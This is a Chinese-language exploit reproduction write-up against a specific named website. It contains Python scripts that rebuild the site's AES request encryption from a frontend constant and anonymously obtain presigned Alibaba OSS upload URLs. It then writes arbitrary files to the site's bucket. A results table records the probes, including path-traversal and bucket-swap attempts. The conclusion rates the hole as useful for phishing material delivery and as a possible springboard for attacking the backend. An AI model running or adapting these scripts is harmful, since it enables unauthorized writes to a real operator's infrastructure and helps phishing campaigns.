## 复现脚本（python3 + requests + pycryptodome）

presign.py（签发）：

```python
import base64, hashlib, json, time, uuid
import requests
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

BASE   = "https://www.jxgj.one"
SITE   = "1366"
STATIC = "b2e3d672-9d88-47a7-81b4-9d7ffc62054f"   # 前端公开常量，按租户替换
IV     = b"5421698523412578"

t = STATIC.encode()
key = hashlib.md5(t + hashlib.md5(t).hexdigest().encode()).hexdigest()[2:18].encode()

def enc(obj: dict) -> str:
    # 请求体：AES-128-CBC + ZeroPadding
    raw = json.dumps(obj, separators=(",", ":")).encode()
    raw += b"\x00" * (-len(raw) % 16)
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(raw)).decode()

def dec(b64: str) -> str:
    # 响应体：AES-128-CBC + PKCS7
    return unpad(AES.new(key, AES.MODE_CBC, IV).decrypt(base64.b64decode(b64)), 16).decode()

content = b"ARTEX-PRESIGN-PROBE-" + uuid.uuid4().hex.encode()
body = {"deviceFingerprint": "",
        "fileInfos": [{"fileName": "probe.txt", "fileSize": len(content),
                       "fileType": "image/jpeg",
                       "fileMD5": base64.b64encode(hashlib.md5(content).digest()).decode()}]}

headers = {
    "siteCode": SITE,
    "x-data-mode": "json_cipher",
    # "token": "",        # 关键：留空或整头省略均可
    "Content-Type": "application/json",
    # 前端设备/签名头按现场抓包补齐：sign / device / timestamp / platform ...
}
r = requests.post(BASE + "/hall/api/finance/upload/presigned/urls",
                  headers=headers, json={"encryptString": enc(body)}, timeout=15)
print(r.status_code, dec(r.json()["encryptString"]))
```

put.py（落盘 + 边界）：

```python
import hashlib, requests
# data = dec(...)["data"][0]
path, hdrs = data["path"], dict(data["headers"])
hdrs.pop("Content-Length", None)
host = "https://xxxbyh-1366-ppp.oss-cn-hongkong.aliyuncs.com"
r = requests.put(host + path, data=content, headers=hdrs, timeout=15)
print(r.status_code, r.headers.get("ETag"), hashlib.md5(content).hexdigest().upper())
# 200 + ETag 与内容 MD5 一致 => 真实落盘
r2 = requests.put(host + path, data=content, headers=hdrs, timeout=15)
print(r2.status_code, r2.text[:200])   # 409 FileAlreadyExists
r3 = requests.get(host + path.split("?")[0], timeout=15)
print(r3.status_code, r3.text[:200])   # 403 AccessDenied（private 不可读）
```

## 实测判据（siteCode=1366，2026-11-11）

| 动作 | 结果 |
|---|---|
| POST 签发（token 头省略） | 200，code=1，data[0].objectKey=external-upload/finance/upload/user-357707409/&lt;32hex&gt;.jpg，path 带 x-oss-credential/signature（AK LTAI5t5...，cn-hongkong，expires=3600） |
| PUT 上述 path | 200，ETag "64830BEFC60A30CE1D37C452BAEDA290" = MD5(content) |
| 同 URL 二次 PUT | 409 FileAlreadyExists（x-oss-forbid-overwrite） |
| 裸 GET 对象 | 403 AccessDenied |
| 带签名 URL 做 GET | 403 SignatureDoesNotMatch |
| GET jxyl2.vip/external-upload/... | 403 AccessDenied |
| 同签名换 key / %2e%2e%2f 穿越到 siteadmin/ / 去 x-oss-object-acl 头 / 换桶 kke172-1366-ppp | 全部 403 SignatureDoesNotMatch |
| body 与声明 Content-MD5 不符 | 400 InvalidDigest |
| fileType=text/html | 4105100 |
| 随机 token / 极简头（无设备签名头） | 410099 当前设备已被登出 |
| jxyl2.vip 同路径 POST | MethodNotAllowed（该域是桶根 CDN，不是 API 域） |

## 结论与边界

- 成立：匿名（无账号、无 token）取得 OSS 预签名 PUT，可向站点资源桶固定前缀写入任意字节，实测真实落盘。
- 不成立：不能回读（private）；不能覆盖已有对象（forbid-overwrite）；不能改写入路径/前缀（签名绑 key）；不能公共化（签名绑 ACL 头）；不能跨桶。
- 因此影响面是「匿名数据写入/占位 + 钓鱼素材投递」，不是「前端 SPA 投毒」或「公开文件托管」。作为后续打后台的跳板价值有限，但可作为租户/桶归属与设备门禁机制的判据。